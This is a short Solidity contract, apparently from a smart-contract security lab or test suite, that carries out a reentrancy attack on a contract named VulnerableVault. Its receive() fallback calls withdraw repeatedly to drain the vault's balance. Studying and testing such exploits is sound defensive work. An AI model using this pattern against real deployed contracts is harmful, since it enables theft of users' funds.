// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {VulnerableVault} from "../VulnerableVault.sol";

contract ReentrancyAttacker {
    VulnerableVault public immutable vault;
    uint256 private unit;

    constructor(VulnerableVault vault_) {
        vault = vault_;
    }

    function attack() external payable {
        unit = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw(unit);
    }

    receive() external payable {
        if (address(vault).balance >= unit) vault.withdraw(unit);
    }
}